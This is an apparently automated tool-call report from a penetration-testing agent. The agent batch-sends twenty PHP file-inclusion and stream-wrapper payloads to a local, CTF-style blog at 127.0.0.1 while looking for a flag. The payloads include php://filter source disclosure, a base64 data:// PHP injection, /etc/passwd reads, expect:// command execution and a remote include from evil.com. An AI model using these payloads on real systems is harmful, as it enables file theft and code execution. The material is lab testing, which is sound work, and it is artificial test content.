# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-15
- **Identifier**: stream_wrapper_dot_seq_tests
- **Call ID**: 3IfpSO8MRrDOx9PjG2vdSWgibGu

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 10
delay-seconds: 0
https: "no"
max-body-size: 512
method: GET
paths: |-
    /post.php?id=./././././EternalBlue
    /post.php?id=./././././flag
    /post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue
    /post.php?id=php://filter/convert.base64-encode/resource=EternalBlue
    /post.php?id=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+
    /post.php?id=phar://EternalBlue
    /post.php?id=zip://test.zip
    /post.php?id=glob://*
    /post.php?id=file:///etc/passwd
    /post.php?id=http://127.0.0.1:32798/
    /post.php?id=https://evil.com/shell
    /post.php?id=zlib:///etc/passwd
    /post.php?id=compress.zlib://php://filter/read=convert.base64-encode/resource=EternalBlue
    /post.php?id=expect://id
    /post.php?id=ssh2.exec:/etc/passwd
    /post.php?id=ogg://audio
    /post.php?id=netdoc:///etc/passwd
    /post.php?id=ldap://localhost
    /post.php?id=ftp://localhost/etc/passwd
    /post.php?id=ldaps://localhost
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 20
[info] Concurrency: 10, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/20] /post.php?id=./././././EternalBlue -> Status: 200, Size: 7600 bytes
[info] [10/20] /post.php?id=http://127.0.0.1:32798/ -> Status: 200, Size: 22 bytes
[info] [2/20] /post.php?id=./././././flag -> Status: 200, Size: 22 bytes
[info] [4/20] /post.php?id=php://filter/convert.base64-encode/resource=EternalBlue -> Status: 200, Size: 22 bytes
[info] [6/20] /post.php?id=phar://EternalBlue -> Status: 200, Size: 22 bytes
[info] [7/20] /post.php?id=zip://test.zip -> Status: 200, Size: 22 bytes
[info] [13/20] /post.php?id=compress.zlib://php://filter/read=convert.base64-encode/resource=EternalBlue -> Status: 200, Size: 22 bytes
[info] [5/20] /post.php?id=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+ -> Status: 200, Size: 22 bytes
[info] [3/20] /post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue -> Status: 200, Size: 22 bytes
[info] [8/20] /post.php?id=glob://* -> Status: 200, Size: 22 bytes
[info] [9/20] /post.php?id=file:///etc/passwd -> Status: 200, Size: 22 bytes
[info] [11/20] /post.php?id=https://evil.com/shell -> Status: 200, Size: 22 bytes
[info] [12/20] /post.php?id=zlib:///etc/passwd -> Status: 200, Size: 22 bytes
[info] [14/20] /post.php?id=expect://id -> Status: 200, Size: 22 bytes
[info] [15/20] /post.php?id=ssh2.exec:/etc/passwd -> Status: 200, Size: 22 bytes
[info] [16/20] /post.php?id=ogg://audio -> Status: 200, Size: 22 bytes
[info] [18/20] /post.php?id=ldap://localhost -> Status: 200, Size: 22 bytes
[info] [17/20] /post.php?id=netdoc:///etc/passwd -> Status: 200, Size: 22 bytes
[info] [19/20] /post.php?id=ftp://localhost/etc/passwd -> Status: 200, Size: 22 bytes
[info] [20/20] /post.php?id=ldaps://localhost -> Status: 200, Size: 22 bytes
[info] === Batch Request Summary ===
[info] Total: 20, Success: 20, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-394018678.txt
[info] === Batch HTTP Request Results ===
Total Requests: 20
Successful: 20
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /post.php?id=./././././EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)

--- Request #10 ---
Path: /post.php?id=http://127.0.0.1:32798/
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #2 ---
Path: /post.php?id=./././././flag
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #4 ---
Path: /post.php?id=php://filter/convert.base64-encode/resource=EternalBlue
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #6 ---
Path: /post.php?id=phar://EternalBlue
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #7 ---
Path: /post.php?id=zip://test.zip
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #13 ---
Path: /post.php?id=compress.zlib://php://filter/read=convert.base64-encode/resource=EternalBlue
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #5 ---
Path: /post.php?id=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #3 ---
Path: /post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #8 ---
Path: /post.php?id=glob://*
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #9 ---
Path: /post.php?id=file:///etc/passwd
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #11 ---
Path: /post.php?id=https://evil.com/shell
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #12 ---
Path: /post.php?id=zlib:///etc/passwd
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #14 ---
Path: /post.php?id=expect://id
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #15 ---
Path: /post.php?id=ssh2.exec:/etc/passwd
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #16 ---
Path: /post.php?id=ogg://audio
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #18 ---
Path: /post.php?id=ldap://localhost
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #17 ---
Path: /post.php?id=netdoc:///etc/passwd
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #19 ---
Path: /post.php?id=ftp://localhost/etc/passwd
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #20 ---
Path: /post.php?id=ldaps://localhost
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:37:55 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /post.php?id=./././././EternalBlue                 200      7600      
[info] 10     /post.php?id=http://127.0.0.1:32798/               200      22        
[info] 2      /post.php?id=./././././flag                        200      22        
[info] 4      /post.php?id=php://filter/convert.base64-enco...   200      22        
[info] 6      /post.php?id=phar://EternalBlue                    200      22        
[info] 7      /post.php?id=zip://test.zip                        200      22        
[info] 13     /post.php?id=compress.zlib://php://filter/rea...   200      22        
[info] 5      /post.php?id=data://text/plain;base64,PD9waHA...   200      22        
[info] 3      /post.php?id=php://filter/read=convert.base64...   200      22        
[info] 8      /post.php?id=glob://*                              200      22        
[info] 9      /post.php?id=file:///etc/passwd                    200      22        
[info] 11     /post.php?id=https://evil.com/shell                200      22        
[info] 12     /post.php?id=zlib:///etc/passwd                    200      22        
[info] 14     /post.php?id=expect://id                           200      22        
[info] 15     /post.php?id=ssh2.exec:/etc/passwd                 200      22        
[info] 16     /post.php?id=ogg://audio                           200      22        
[info] 18     /post.php?id=ldap://localhost                      200      22        
[info] 17     /post.php?id=netdoc:///etc/passwd                  200      22        
[info] 19     /post.php?id=ftp://localhost/etc/passwd            200      22        
[info] 20     /post.php?id=ldaps://localhost                     200      22        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
